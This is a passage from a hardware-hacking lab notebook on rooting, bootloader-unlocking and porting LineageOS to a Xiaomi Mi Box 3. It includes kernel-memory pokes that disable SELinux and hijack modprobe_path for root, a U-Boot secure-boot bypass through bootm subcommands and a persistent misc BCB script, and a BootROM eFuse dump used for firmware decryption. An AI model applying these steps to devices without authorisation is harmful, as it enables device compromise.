- `pp_poke --wb8 28b3608 e110000000000000` → `/sys/fs/selinux/avc/cache_threshold`: 4321
- `pp_poke --wb8 2ada728 0000000000000000` → `enforce=0`
- `pp_poke --wb8seq 2869df0:2f646174612f6c6f …` → `modprobe_path = /data/local/tmp/x`
- trigger → `/data/local/tmp/pwned`: `uid=0 gid=0 euid=0 egid=0 ctx=u:r:kernel:s0`

---

## Part II — Bootloader exploit: environment unlock, fastboot, and recovery paths

The Part I root helper runs commands as `uid=0` with `u:r:kernel:s0`, which allows
writing raw block devices. The bootloader environment partition `/dev/block/env` is
`brw------- root root` and inaccessible to the normal shell; it is the target of the
bootloader unlock. Earlier shortcuts (A9 `aml_autoscript`, remote key combo,
`usb_burning`, UART input) were all dead ends on this unit.

### 2.1 Environment partition layout and `lock` patch

- `/dev/block/env` = 4 MiB partition containing one or more 64 KiB environment copies.
- Each 64 KiB copy:
  - `[0x0000:0x0004]` little-endian CRC32 over bytes `0x4..0x10000`;
  - `[0x0004:0x10000]` NUL-separated `key=value` strings, zero-padded; list ends at an empty entry.
- `lock` is an 8-character `LockData_t` string:

```text
index  0     1     2              3          4          5                   6               7
field  major minor unlock_ability reserved1  lock_state lock_critical_state lock_bootloader reserved2
stock  1     0     0              0          1          0                   0               0  = 10001000
target 1     0     1              0          0          0                   0               0  = 10100000
```

- `tools/patch_env_unlock.py --unlock-only` (using Nolen Johnson's `--unlock-only`
  semantics; the sibling `sabrina-unlock-v2`/`ghostlock-sabrina` work is a reference)
  patches only `unlock_ability=1`, `lock_state=0`, `lock_critical_state=0`, then
  recomputes each copy's CRC32.
- `once-env-unlock.sh`:
  1. saves/uses `backups/once-safety-*/env.img` and dumps current `/dev/block/env` to host;
  2. patches it on host with `patch_env_unlock.py`;
  3. writes back 4 MiB via root helper `dd of=/dev/block/env bs=4096; sync`;
  4. reads back first 64 KiB and checks CRC32 + `lock=10100000`.
- `once-env-restore.sh` restores the saved original env image and verifies it.
- No bootloader partition is written and no other env variable is changed (`bootdelay`,
  `upgrade_key` untouched).
- Reboot result: bootloader reports `unlocked: yes`, `secure: no`, orange state;
  Android properties `ro.boot.vbmeta.device_state=unlocked`,
  `ro.boot.verifiedbootstate=orange`.
- Fastboot is entered from rooted Android with `mibox-fastboot` (raw reboot syscall via
  `/data/local/tmp/rebootto fastboot`); `adb reboot bootloader` never enumerated on this
  unit. Fastboot reports `product: once`, `U-Boot 2015.01`, max download 128 MiB, and
  partition sizes (boot 16M, system 1300M, vendor 100M, odm 20M).

### 2.2 Stock dump and the shared-DTB trap

- Full dump before flashing: `~/once/backups/once-full-20261213-043424/` with
  `MANIFEST.txt` (SHA-256 per partition), `by-name.txt`, `proc-partitions.txt`.
- Reference hashes: stock recovery `e2dbea97…`, stock dtb `ac5691ae…`, stock dtbo
  `f7cd9d4a…`.
- `fastboot boot recovery.img` does not work on this 2015.01 U-Boot: returns OKAY but
  falls through to system. Testing a recovery means writing partitions.
- First custom flash wrote dtb+dtbo+recovery. `/dev/dtb` is shared between stock kernel
  and recovery: the 5.15 DTB made both the custom recovery and the stock system fail
  (grey-logo loop). Since fastboot was only reachable from rooted Android, the trap left
  no fastboot path; `aml_autoscript` is ignored on A9 and `usb_burning=echo security
  mode` is a no-op.
- Safe harbor: remote combo boots stock recovery via `recovery_from_udisk` from a FAT32
  USB stick. It has no adb, but can apply the official signed full OTA for `once`:
  - file: `30199226c8b29962145c423a8dccd266c3800542.zip` (~681 MB)
  - SHA-256: `eb835585e319817b0bbd2846202a3d876bb1eb8878ec8c51e5707bf4fff620f9`
  - post-build: `Xiaomi/once/once:9/PI/3934:user/release-keys`; full OTA (all patches 0);
    asserts device `once`, no source-fingerprint check.
  - writes system/vendor/boot/odm/product/rsv, formats param/logo/dtbo, writes stock
    encrypted DTB (`dt.img`), recovery, vbmeta and bootloader; formats metadata, wipes
    cache, preserves data.
  - after OTA: stock boots, bootloader stays unlocked (write_bootloader_image did not
    re-lock), fastboot reachable again.
- Rescue rule: keep `update.zip` on the FAT32 stick permanently; a bad DTB/recovery
  flash can be recovered through stock recovery from USB without opening the box.

### 2.3 Maskrom, TPL, and restoring Android 9

- An attempt to flash an Android 8.0 factory image (`mdz16ab_r2167.img`) failed because
  its OEM partition layout differed from the box's Android 9 Treble layout
  (`_aml_dtb`/`oem`/different system size vs logo/recovery/tee/dtbo/cri_data/misc/param/
  boot/rsv/vendor/odm/metadata/vbmeta/system/product/cache/data), breaking the boot chain
  (`Load bl30` death on UART).
- Maskrom testpoints (`1b8e:c003`) were password-gated (`Need Password`,
  `BAD PASSWORD` via the `update` tool from `radxa/aml-flash-tool`; `readReg` returned
  `BAD `). A 16-byte generic Mi Box maskrom password unlocked it (`Password check OK`).
- `superna9999/pyamlboot`/optimus secure-download protocol, following
  `mrnguyen211190/mibox_firmware_unbrick`: split a stock bootloader partition into DDR
  (`bl[:0xC000]`) and UBOOT (`bl[0xC000:]`) pieces; `to_tpl.py` reaches U-Boot TPL
  burning mode (`identify 0-7-0-16`). eMMC was healthy; USB bulk transfers were flaky
  and needed `usb.reset()` retries.
- The BootROM unsigned-code loader vulnerability used for the later read-only eFuse dump
  (`once-secboot-dump.sh` / `amlogic-usbdl` payload `memdump_efuse`) was published by
  Frederic (`frederic/amlogic-usbdl`) and extended to S905/S905X/S905W by Raxone
  (`Raxone/amlogic-usbdl_s905_s905x_s905w`).
- Correct restore source: Android 9 PI/3934 full OTA. Extracted `system.new.dat.br` with
  brotli + `sdat2img.py`; `flash_a9.py` downloads per partition and polls SHA-1 verify
  (`Continue:34` means still hashing); `finalize_a9.py` writes encrypted dtb, bootloader
  user area and boot0/boot1 (`0x200` zero prefix + bl2), clears misc, sets
  `upgrade_step=4` and `force_auto_update=false` + saveenv.
- Cold power-cycle showed clean A9 secure chain: BL2 Jan 2019, BL31/TEE 2021, all
  `R1024 check pass`; production U-Boot then goes UART-silent.
- UART pads are the vertical pair near the SoC shield, 115200 8N1, 3.3 V; captures in
  `~/once/unbrick/work/uart3.log` and `uart4.log`.

### 2.4 What the unlock does and does not do

- Gives: orange/unlocked fastboot, full stock backup, reproducible rescue path, ability
  to flash/test recovery builds, access to U-Boot environment script.
- Does not disable Amlogic secure boot: `fastboot getvar secure:no` only reflects AVB/
  fastboot state; BL2 AMLC and BL31 AMLSECU checks still reject unsigned images.
  `recovery_from_udisk` still calls `bootm` and fails on the AMLSECU check.
- The U-Boot environment reveals the boot scripts used in Part III (`recovery_from_udisk`,
  `recovery_from_flash`, `preboot` with `bcb uboot-command`, `loadaddr`, `dtb_mem_addr`).

---

## Part III — Reading the disassembled files: secure-boot bypass and LineageOS 24.0 bring-up

> The technical lab notebook for the post-unlock work: secure boot, BL2/BL31/U-Boot
> disassembly, the BCB/`bootm` bypass, first 5.15 boots, the partition-table mismatch,
> and the GXL HDMI clock bug.
>
> Work was performed on the same personally owned box (MDZ-16-AB, `once`, Amlogic S905
> GXL). The stock partition set and a signed OTA restore path were kept before each
> experiment. No OEM signature was forged and no bootloader/environment partition was
> modified by the bypass described here.

---

## 0. One-page summary

- **Starting point:** RAM-only root on stock Android TV 9 (`PI/3934`, kernel 4.9.113)
  from Part I, then bootloader environment unlock (`lock 10100000`) giving
  fastboot unlocked/orange.
- **Wall:** Amlogic secure boot remains active even in the unlocked/orange state.
  - BL2 verifies the AMLC bootloader container (RSA-1024 + SHA-256 + AES-CBC).
  - BL31/TEE (`Amlogic-secure-boot-module-v0.4`) verifies the kernel `AMLSECU!` container
    through SMC `0x820000ff` (`aml_sec_boot_check`, cmd `0x40`).
  - A blank-signature stock recovery was rejected with `ERR = 1752`; a raw gzip kernel
    without the container failed with `0x726 = 1830`.
- **Bypass:** two flaws in the 2019/2021 vendor U-Boot (`2015.01-gada51b0-dirty`):
  1. `do_bootm()` dispatches a non-numeric first argument to `do_bootm_subcommand()`
     **before** the SMC check. The sequence `bootm start 1080000; bootm loados;
     bootm prep; bootm go` boots an unsigned Android image normally.
  2. `preboot` runs `bcb uboot-command`; `do_bcb` executes the 768-byte script at
     `misc+0x40` via `run_command()`. If the script ends in `bootm go`, U-Boot never
     returns, so the BCB persists; if the script returns (e.g. no USB stick), `do_bcb`
     clears the first `0x340` bytes of `misc` and stock boot proceeds.
- **First 5.15 boots:** custom kernel booted to recovery userspace after fixing two
  `osd_fb.c` bugs (NULL `compatible` string in `osd_probe()`, and `free_reserved_mem()`
  reclaiming a `no-map` region after 60 s). The USB OTG probe-order panic was fixed
  earlier (`dwc_otg` `EPROBE_DEFER` handling).
- **Partition mystery:** the 5.15 amlmmc driver only read a stored eMMC `MPT` table at
  36 MiB; this box has no MPT and no GPT. The stock 4.9 kernel got the layout from the
  live device tree `/partitions` node. A fallback parser `get_partition_from_dts()` was
  added, and `partition_mbox_once.dtsi` was rewritten with the full 20-entry stock order
  and sizes. Result: `mmcblk0p01..p20` match the stock table byte-for-byte.
- **Root adb in recovery:** once `/dev/block/misc` exists, recovery mounts `cache`/`data`,
  clears the BCB, and brings up `adbd`. USB is now a debug channel, not just a boot medium.
- **Display:** the TV rejected the mode as H=34.2 kHz / V=30 Hz. `set_gxl_hpll_clk_out()`
  was an empty stub in `hw_gxl.c`, leaving the bootloader multiplier M=123 (~2.97 GHz DCO)
  instead of M=247 (5.94 GHz DCO), halving every pixel clock. Commit `5f059ad22` fixes the
  5.94 GHz case; recovery inherits U-Boot's mode, so a forced modeset triggers the new
  value (`cntl=0xc00002f7`). minui was drawing to simplefb `fb0` instead of OSD `fb1`;
  remapping fb0→fb1 and restarting recovery displays the menu. Automation, OSD scaling,
  and the Bluetooth remote remain open.

---

## 1. Target and boot chain

| Item | Value |
|---|---|
| Model | Xiaomi Mi Box 3, MDZ-16-AB, codename `once` |
| SoC | Amlogic S905 (GXL), 4× Cortex-A53, Mali-450 MP3 |
| RAM / storage | 2 GB RAM, 8 GB eMMC (7.28 GiB user area) |
| Stock system | Android TV 9, build PI/3934, kernel 4.9.113 (2021-09-28), 32-bit userspace (armv8l) |
| Boot chain | BL1 mask ROM → BL2 (`gxl g152d217`, 2019-01-14) → BL31/TEE (ATOS, 2021) → BL33 U-Boot `2015.01-gada51b0-dirty` (2021-09-28) |
| Fastboot state | unlocked `yes`, `secure:no`, orange state |
| ADB serial | `13878580326574` (always pass `-s`; other devices are attached to the host) |

The bootloader environment was unlocked via the stock-root ADB helper, writing
`lock 10100000` to the environment partition. This is Android AVB/fastboot state only:
the fused Amlogic checks in BL2/BL31 are still enforced.

### 1.1 Serial console

UART pads are the vertical pair near the SoC shield, 115200 8N1, 3.3 V. On the A9
bootloader, BL1/BL2/BL31/TEE print to UART, but the production U-Boot is silent and does
not accept input (unlike the older A8 build `g0a1e56b` from June 2018). All boot logs in
this dossier are from `/dev/ttyACM0` captured at 115200.

---

## 2. Secure boot details

### 2.1 BL2 / AMLC

- BL2 runs from the bootloader partition after an AMLC container check.
- Container: RSA-1024 header (0x200 bytes, 4 blocks of 128 bytes) plus AES-CBC payload.
- The payload's first 0x200 bytes are stored rotated at the end of the segment; BL2
  copies the rotated 0x200 bytes back to the front before use. The decrypted runtime
  image (`a9_plain`) starts at `0xd9000010`; its first 16 bytes are the AES-CBC IV.
- In secure mode (`AO_SEC_GP_CFG` bit 4 = 1, confirmed on this unit by
  `aml log : R1024 check pass!` lines), `verify_amlc` (BL2 offset `0x8990`):
  - verifies the four RSA blocks against the OEM key,
  - validates the AMLC header and SHA-256 over the ciphertext,
  - decrypts the payload with AES-CBC (key/IV in the header),
  - then executes it.
- Without the OEM private key, the AMLC header cannot be regenerated.

### 2.2 BL31 / AMLSECU

- The secure monitor contains the module strings `AMLSECU!`,
  `aml log : R%d`, and ` check fail with ERR = %d`
  (`Amlogic-secure-boot-module-v0.4`).
- Kernel images are Android boot images whose kernel payload at offset `0x800` starts with:

```text
offset 0x800: 41 4d 4c 53 45 43 55 21  05 09 00 00  ...
              A  M  L  S  E  C  U  !  ver 0x0905
```

- The AMLSECU header is 0x140 bytes at image offset `0x800`; it includes the magic,
  version `0x0905`, `nBlkCnt = 3`, timestamp, and three `t_aml_enc_blk` entries
  (0x60 bytes each). Each `t_aml_enc_blk` records `nOffset`, `nRawLength`,
  `nSigLength`, `nAlignment`, `nTotalLength`, and `SHA2KeyID` (plus padding).
- The module hashes `addr[0:0xe00]` and verifies a 512-byte RSA signature at `+0xe00`;
  each AMLC block carries its own RSA/SHA-256/AES metadata and is verified/decrypted at
  BL31 `0x1c17c`. The kernel block's first `0x800` bytes of ciphertext are stored rotated
  at the tail of the block (`nOffset + nSigLength`) and copied back during decryption.
- Kernel payload type is selected by Android boot image field `0x28 == 1`; if the image
  has no wrapper, BL31 `0x1ca2c` compares the copied 0x140-byte header against
  `AMLSECU!` and returns `0x726 = 1830` on mismatch.
- Entry point from U-Boot: SMC `0x820000ff`, `x1 = 0x40`
  (`AML_D_P_IMG_DECRYPT`) with `loadaddr = 0x1080000`, length `0x1800000`, flag 7.
- Relevant BL31 offsets include `0x1ca2c` (magic check), `0x1c90c` (RSA-1024 check),
  and `0x1c17c` (block verification/decryption).

### 2.3 Three observed outcomes

| Test image | Result | UART evidence |
|---|---|---|
| Raw recovery kernel (gzip at +0x800, no AMLSECU wrapper) | Stops before kernel; hangs at DVFS init | `domain-0 init dvfs: 4` (no kernel messages) |
| Stock recovery with the 512-byte RSA signature zeroed (image offset `0xe00..0xfff`), ciphertext intact | Rejected; box powers off | `aml log : R~1024 check fail with ERR = 1752` |
| Stock image with valid OEM signature | Boots | `aml log : R1024 check pass!` |

The blank-signature test proves the RSA signature is verified cryptographically even
when fastboot reports `secure:no` / orange. The AMLSECU wall is independent of the
bootloader unlock state.

### 2.4 The `recovery_from_udisk` false lead

The U-Boot environment script loads `recovery.img` and `dtb.img` from USB and calls
`bootm ${loadaddr}` without `imgread`. That looked like it might skip the secure check,
but the SMC call lives inside `do_bootm()`, so the attempt still failed with
`0x726 = 1830` (missing `AMLSECU!` magic). The update script then fell through to
`recovery_from_flash`, which booted the stock 4.9 recovery kernel while the USB DTB was
still at `0x1000000`, producing a `dwc_otg` panic and returning to stock Android.

### 2.5 Unpacking the stock A9 recovery image

The same eFuse/BootROM work unlocks the stock Android boot images. Reference:
`yangfl/s905-decrypt` (Phicomm N1/S905D AMLC notes), adapted for the 1024-bit RSA
headers and the AMLSECU/Android 9 layout.

1. **Bootloader decrypt:** eFuse AES key (`aeskey.bin`, 32 bytes, AES-256-CBC, IV zero)
   decrypts `bootloader.img` → `a9_bootloader_dec.bin` / `a9_plain` → FIP (`parts/fip.bin`).
2. **AMLC header recovery:** the FIP key database contains the 1024-bit RSA public key
   for key ID `ef8996bd5ce1740a66a97d9654bb18f282fc3aef4beb7fbf4fc7e4bc47601492`
   (e = 0x10001). Each AMLC block starts with a 0x100-byte RSA-encrypted header; because
   the key is 1024-bit, apply the public operation (`m^e mod N`) to the two 0x80-byte
   chunks and concatenate the 0x80-byte results. The plaintext is the 0x100-byte AMLC
   header (magic `AMLC` at +12 and mirror +0xfc).
3. **Header fields** (little-endian): `headersize = 0x200`, `encrypted = 1`,
   `firstblk`, `blksize = 0x200`, `encsize`, `decsize`, SHA-256, `key` (AES-256),
   `iv` (16 bytes), `desc` (`AES-CBC2021/09/28 18:30:…`).
4. **Payload decrypt:** for `encsize` bytes following the 0x200-byte header area, the
   encrypted stream is rotated by `headersize`: logical stream =
   `enc[-0x200:] + enc[:-0x200]`. Decrypt with AES-256-CBC (`-nopad`, key/iv from header);
   output length is `decsize`.
5. **Kernel rotation:** the kernel block's first 0x800 bytes are stored at the end of
   the boot-image data at `0xf96800` (`second nOffset + second nSigLength`); BL31 copies
   them back to `loadaddr + 0x800` after verifying the boot image signature. Restoring
   those bytes reveals the kernel AMLC header and payload.

Results for stock recovery image SHA-256
`e2dbea976f6193aa6704b5cfcf7ef6f00494100f85d6745e623df71dcea89fed`
(Android boot header v1, page 2048, kernel_size 0x96e000, ramdisk_size 0x619000,
second_size 0xf000):

- `kernel.decrypted` (9,885,696 bytes gzip) → `kernel.Image` 26,743,296 bytes ARM64
  kernel, `Linux version 4.9.113-g72d7d04-dirty ... #1 SMP PREEMPT Tue Sep 28 18:17:00 CST 2021`.
- `ramdisk.decrypted` (6,392,832 bytes gzip) → `ramdisk.cpio` 10,274,560 bytes cpio →
  129 extracted files including `sbin/recovery` (1,819,700 bytes, ELF 32-bit ARM static
  stripped), `init`, `adbd`, `busybox`, `etc/recovery.fstab`, `init.recovery.amlogic.rc`.
- `second.decrypted` (59,904 bytes) = OTA `dt.img` (59,424 bytes, itself the still
  `defendkey`-encrypted blob starting with key ID `ef8996bd…`) + 480 zero bytes; no raw
  FDT magic. Use `~/once/fdt.dtb` for the live decompiled DT.
- Workspace: `~/once/disasm-stock-recovery/` with `kernel.bin`, `kernel.decrypted`,
  `kernel.Image`, `ramdisk.decrypted`, `ramdisk.cpio`, `ramdisk/`, `second.bin`,
  `second.decrypted`, `disasm/sbin_recovery.disasm` (17 MB), `disasm/init.disasm`
  (15 MB), `SHA256SUMS`.

---

## 3. U-Boot A9 analysis and the bypass

### 3.1 Decompressing BL33

The BL33 blob in the A9 bootloader uses a custom LZ4 container:
descriptor (0x5c bytes) + block header (0x24 bytes) + raw LZ4 blocks. Decompressed to
`unbrick/work/secboot-analysis/bl33_decompressed.bin` (~867 KB, version string
`U-Boot 2015.01-gada51b0-dirty (Sep 28 2021 - 18:09:56)`).

### 3.2 `do_bootm()` and the subcommand table

- `do_bootm()` is around U-Boot offset `0xcc9c`.
- Numeric first argument: calls `aml_sec_boot_check(AML_D_P_IMG_DECRYPT, loadaddr,
  0x1800000, 7)` through wrapper `0x1ea8` (SMC `0x820000ff`), then does normal image
  parsing and AVB handling.
- Non-numeric first argument: branches to `do_bootm_subcommand()` before the SMC call.
- Subcommand table at `0xa7c20`:

```text
start    state 0x1 | 0x2 | 0x4
loados   state 0x8
ramdisk  state 0x10
fdt      state 0x20
cmdline  state 0x40
bdt      state 0x80
prep     state 0x100
fake     state 0x200
go       state 0x400
```

The working boot sequence is:

```text
bootm start 1080000; bootm loados; bootm prep; bootm go
```

`bootm prep` runs `image_setup_linux()` and `go` jumps EL2→kernel. The image at
`0x1080000` is our LineageOS recovery (raw kernel gzip, no AMLSECU wrapper); the DTB
is loaded separately at `0x1000000` (U-Boot's `dtb_mem_addr`).

### 3.3 `preboot` and `bcb uboot-command`

Stock `preboot`:

```text
run cmdline_keys; run bcb_cmd; run factory_reset_poweroff_protect;
run upgrade_check; run init_display; run storeargs;
bcb uboot-command; run switch_bootmode;
```

`do_bcb` (~`0x13e00`) reads `0x440` = 1088 bytes from `misc`:

```text
0x00  command[32]    "uboot-command"
0x20  status[32]     "N/A"
0x40  recovery[768]  NUL-terminated U-Boot command script
0x340 .. 0x43f       zero padding (total 1088 bytes)
```

- `command` is matched against `boot-recovery` or the prefix passed to `bcb` (`uboot-command`).
- The `recovery` string is passed to `run_command()`.
- If `run_command()` returns, `do_bcb` zeroes the first `0x340` bytes (832 bytes) and
  writes `misc` back.
- If the script finishes with `bootm go`, U-Boot never regains control; the BCB remains
  in `misc` and fires again on the next boot.

### 3.4 BCB payload

Default payload (1088 bytes, SHA-256
`49d45f8df62804a3d93eed68656bf7b1a9530c37513570872a79f5fc42c1f95e`):

```text
usb start 0; if fatload usb 0 1080000 recovery.img; then if fatload usb 0 0x1000000 dtb.img; then if bootm start 1080000; then if bootm loados; then if bootm prep; then bootm go; fi; fi; fi; fi; fi
```

Script length is 197 bytes; trailing bytes in `recovery[768]` are zero.

Fallback: if the USB stick is missing or `fatload` fails, the nested `if` evaluates
false, the script returns, `do_bcb` clears the BCB, and U-Boot continues with the stock
`switch_bootmode` path.

### 3.5 `mibox-bcb` tool

Installed at `~/.local/bin/mibox-bcb`:

```text
mibox-bcb [arm] [--recovery NAME] [--dtb NAME] [--no-dtb]
               [--recovery-addr ADDR] [--dtb-addr ADDR]
mibox-bcb [arm] --cmd '<uboot script>'
mibox-bcb build [same options]       # print script/sha256, no ADB
mibox-bcb --dry-run
mibox-bcb show                       # decode current misc BCB
mibox-bcb clear                      # write 1088 zero bytes
mibox-bcb restore FILE               # restore an 1088-byte backup
```

Properties:
- hardcoded ADB serial `13878580326574`, checks `ro.product.device=once` and
  `ro.serialno=13878580326574`;
- arms the RAM-only root exploit (`pp_poke --pwn`) if `/data/local/tmp/r` is not root yet;
- backs up current `misc` first 1088 bytes to `~/once/bcb-backups/misc-before-<UTC>.bin`;
- reads back and compares; restores backup on mismatch;
- never reboots by itself (the single USB-A port needs a cable/stick swap).

Practical lesson: a delayed `nohup setsid ... sleep 120; /system/bin/reboot` did not
fire; manual power-cycle worked. The BCB persists while the box is off, so no race timer
is needed.

---

## 4. First 5.15 boots and kernel bugs

### 4.1 `dwc_otg` probe-order panic (commit `c059c0ce2`)

`clk_enable_usb_gxl()` called `devm_clk_get()` for `usb_general`, `usb1`,
`usb1_to_ddr` and passed the results straight to `clk_prepare_enable()` without
`IS_ERR()`. The bring-up console configs changed initcall order, so the USB controller
probed before the clock controller, received `ERR_PTR(-EPROBE_DEFER)`, and dereferenced
it:

```text
clk_prepare+0x1c/0x60
clk_enable_usb_gxl+0x44/0xe8
clk_enable_usb+0x174/0x198
dwc_otg_driver_probe+0x4c8/0x1428
Kernel panic - not syncing: Attempted to kill init! exitcode=0x0b
```

Fix: check `IS_ERR()` after each `devm_clk_get()` and propagate the real error; in
`dwc_otg_driver_probe()`, return `retval` instead of hardcoded `-ENODEV` so
`-EPROBE_DEFER` retries once the clock provider exists.

### 4.2 Early framebuffer console (commit `f1a302ee2`, DNM)

To see kernel logs on HDMI before the OSD module loads, once_defconfig enables
`CONFIG_FB_SIMPLE`, `CONFIG_FRAMEBUFFER_CONSOLE`, `CONFIG_VT`, and extends the command
line with `console=tty0`. A `simple-framebuffer` node points at the U-Boot logo surface
(`0x3d800000`, 1280×720, x8r8g8b8). The `/reserved-memory/linux,meson-fb` region is
pinned `no-map`.

This proved useful but also created the two OSD bugs below because the node lacked
properties the full OSD driver expected.

### 4.3 NULL `compatible` in `osd_probe()` (commit `704af3b83`)

Log:

```text
[    4.566431] Unable to handle kernel read from unreadable memory at virtual address 0000000000000000
[    4.661147] pc : __pi_strcmp+0xb8/0xf0
[    4.665948] lr : osd_probe+0x4a8/0xcb0
[    4.746... ] x0 : 0000000000000000
```

Cause: `of_get_property(mem_node, "compatible", NULL)` returned `NULL` because
`linux,meson-fb` had only `reg`/`no-map`; the driver called `strcmp(compatible,
"shared-dma-pool")` without a NULL check.

Fixes:
- DTB: add `compatible = "shared-dma-pool"` to `linux,meson-fb` (without `reusable`,
  so `is_cma` remains false and the fixed reserved-memory region is used);
- kernel: `if (compatible && !strcmp(compatible, "shared-dma-pool") && reusable)`.

After this the log showed `aml_media: osd probe OK` at ~4.8 s, HDMI 1080p60h mode set,
and recovery first/second stage init ran.

### 4.4 60-second `mem_free_work` panic (same commit)

Log:

```text
[   64.627789] aml_media: free_reserved_mem 4596 logo start_addr=3d800000, end=3e000000
[   64.634865] Unable to handle kernel paging request at virtual address ffffff803d800000
[   64.776866] Workqueue: events mem_free_work
[   64.790190] pc : __memset+0x16c/0x188
[   64.794923] lr : aml_free_reserved_area+0x78/0x124
```

`osd_probe()` schedules `mem_free_work()` after 60 s to reclaim `fb_memsize[0]`
(8 MiB at `0x3d800000`). Because the node is not `reusable` (`is_cma == false`), the
work calls `free_reserved_mem()` → `aml_free_reserved_area(__va(start), ...)`, which
memsets through the linear mapping. A `no-map` reserved region has no linear map, so
the write faults.

Fix: guard with `memblock_is_map_memory(start)` and skip reclaim:

```text
aml_media: free_reserved_mem: fb reserved area 3d800000 is no-map, skip reclaim
```

### 4.5 Other boot log noise

- `[mmc]: magic error` / `partition verified error` — real issue, see section 5.
- `read format in dts failed, ret = -1` — `codec_mm.c` format lookup; benign.
- `get hdmitx-gpios-hpd/scl/sda error` — missing GPIO properties in bring-up DTS.
- `[efuse-unifykey]: failed to find match efuse key` — benign during bring-up.
- `Kernel image misaligned` — U-Boot loads at `0x1080000` (not 2 MiB aligned).
- Duplicate `console=`/`earlycon=` — stock `storeargs` plus image cmdline; produces
  earlycon on UART and tty0/simplefb on HDMI.
- `di_probe` WARN backtrace from `rdma_write_reg` before vsync; non-fatal, `di_probe`
  continues.

---

## 5. Partition table: no MPT, no GPT, table in DT

### 5.1 What the 5.15 driver expects

`drivers/mmc/host/mmc_dtb.c` (compiled with `CONFIG_AMLOGIC_DTS_PARTITION=y` in this
tree) looks only for an on-eMMC table:

```c
#define MMC_PARTITIONS_MAGIC        "MPT"
#define MMC_BOOT_PARTITION_SIZE     (4 * SZ_1M)
#define MMC_BOOT_PARTITION_RESERVED (32 * SZ_1M)
/* start block = (4 MiB + 32 MiB) >> blkbits = 36 MiB = LBA 73728 */
```

Structures:

```c
struct partitions {
    char name[16];
    u64 size;
    u64 offset;
    unsigned int mask_flags;
}; /* sizeof = 40 bytes */

struct mmc_partitions_fmt {
    char magic[4];
    unsigned char version[12];
    int part_num;
    int checksum;
    struct partitions partitions[32];
}; /* 24 + 32*40 = 1304 bytes */
```

Checksum: sum of the `part_num * 10` u32 words covering the partition entries.
The read uses 3 × 512-byte blocks starting at byte offset `0x2400000`.

On this box, `dd if=/dev/block/mmcblk0 bs=512 skip=73728 count=4` returned all zeros.
`dd ... bs=512 skip=1 count=1` had no `EFI PART` signature (LBA1 is encrypted
bootloader data). `grep -a -b -o MPT` on the first 64 MiB and on `mmcblk0boot0` found
nothing. Yet the stock 4.9 system exposes 20 partitions.

### 5.2 The live device tree

On stock Android 9, `/proc/device-tree/partitions/` exists and contains partition
definitions. The stock 4.9 kernel created `mmcblk0p1..p20`; the 2019 U-Boot passes the
partition list through the live device tree rather than writing an MPT to eMMC.

The stock FDT `/partitions` node had `parts = <17>` in the dump, while the stock 4.9
boot log and `/proc/partitions` had 20 block devices. The three fixed-zone entries
`bootloader`, `reserved`, and `env` were not in the live node, and `cache` sits in the
fixed early zone in the stock physical layout. Because the fallback lays entries out
contiguously from offset 0, the complete 20-entry order and sizes were taken from the
stock 4.9 boot log.

### 5.3 Final 20-entry layout (from the working 5.15 boot)

| # | Name | Offset | Size | Mask |
|---:|---|---:|---:|---:|
| 1 | bootloader | `0x00000000` | 4 MiB | 1 |
| 2 | reserved | `0x00400000` | 8 MiB | 1 |
| 3 | cache | `0x00c00000` | 256 MiB | 2 |
| 4 | env | `0x10c00000` | 4 MiB | 1 |
| 5 | logo | `0x11000000` | 4 MiB | 1 |
| 6 | recovery | `0x11400000` | 24 MiB | 1 |
| 7 | tee | `0x12c00000` | 32 MiB | 1 |
| 8 | dtbo | `0x14c00000` | 8 MiB | 1 |
| 9 | cri_data | `0x15400000` | 8 MiB | 2 |
| 10 | misc | `0x15c00000` | 8 MiB | 1 |
| 11 | param | `0x16400000` | 16 MiB | 2 |
| 12 | boot | `0x17400000` | 16 MiB | 1 |
| 13 | rsv | `0x18400000` | 16 MiB | 1 |
| 14 | vendor | `0x19400000` | 100 MiB | 1 |
| 15 | odm | `0x1f800000` | 20 MiB | 1 |
| 16 | metadata | `0x20c00000` | 16 MiB | 1 |
| 17 | vbmeta | `0x21c00000` | 2 MiB | 1 |
| 18 | system | `0x21e00000` | 1300 MiB | 1 |
| 19 | product | `0x73200000` | 106 MiB | 1 |
| 20 | data | `0x79c00000` | 5508 MiB (fills device) | 4 |

Offsets given in MiB for readability.

### 5.4 Driver fallback (commit `a3fa23884`)

In `aml_emmc_partition_ops()`:

```c
ret = mmc_read_partition_tbl(card, pt_fmt);
if (ret != 0) /* no stored MPT (once): build from /partitions DTS */
    ret = get_partition_from_dts(disk, pt_fmt);
if (ret == 0)
    ret = add_emmc_partition(disk, pt_fmt);
```

`get_partition_from_dts()`:

- finds `/partitions`, reads `parts` (must be 1..32);
- for each `part-%u`, follows the phandle, reads `pname`, `size` as two u32 cells,
  `mask` as u32;
- handles `size = {0xffffffff, 0xffffffff}` as "fill to end of disk";
- sets `offset` cumulatively from 0;
- fills `pt_fmt`, `part_num = parts`, magic `"MPT"`, and checksum;
- calls the existing `add_emmc_partition()`.

### 5.5 Device tree (commit `14f41acdb`)

`partition_mbox_once.dtsi` was rewritten with `parts = <20>` and `part-0..part-19`
matching the table above, adding nodes for `bootloader`, `reserved`, and `env`.
The comment notes that order+size must match the stock table byte-for-byte; even a
single ordering error would shift `system`/`data` and risk corruption.

### 5.6 Result log

```text
[mmc]: [mmc_read_partition_tbl]: partition verified error
[mmc]: get_partition_from_dts: built 20 partitions from DTS /partitions
[mmc]: [mmcblk0p01]           bootloader  offset 0x000000000000, size 0x000000400000
[mmc]: [mmcblk0p02]             reserved  offset 0x000000400000, size 0x000000800000
...
[mmc]: [mmcblk0p06]             recovery  offset 0x000011400000, size 0x000001800000
...
[mmc]: [mmcblk0p12]                 boot  offset 0x000017400000, size 0x000001000000
...
[mmc]: [mmcblk0p20]                 data  offset 0x000079c00000, size 0x000158400000
[mmc]: Exit aml_emmc_partition_ops OK.
```

After this, recovery mounted `/dev/block/cache`, `/dev/block/data`, cleared BCB from
`misc`, and started `adbd` on the USB port.

---

## 6. Display bring-up

### 6.1 Symptom

TV OSD showed:

```text
Signal entré hors limites ! mode atual : H = 34.2kHz, V = 30Hz
Basculer le mode sur : 1920 x 1080 60Hz
Mise en veille dans 28 secondes.
```

1080p60 expected H ≈ 67.5 kHz / V = 60 Hz; 720p came out around H = 23 kHz, also half.
Kernel logs showed:

```text
hdmitx: alread display in uboot
vout: init mode 1080p60hz set ok
hdmitx: config HPLL = 5940000 frac_rate = 1
```

ENCP timing registers were correct (`Htotal = 2200`, `Vtotal = 1125`), and the TMDS
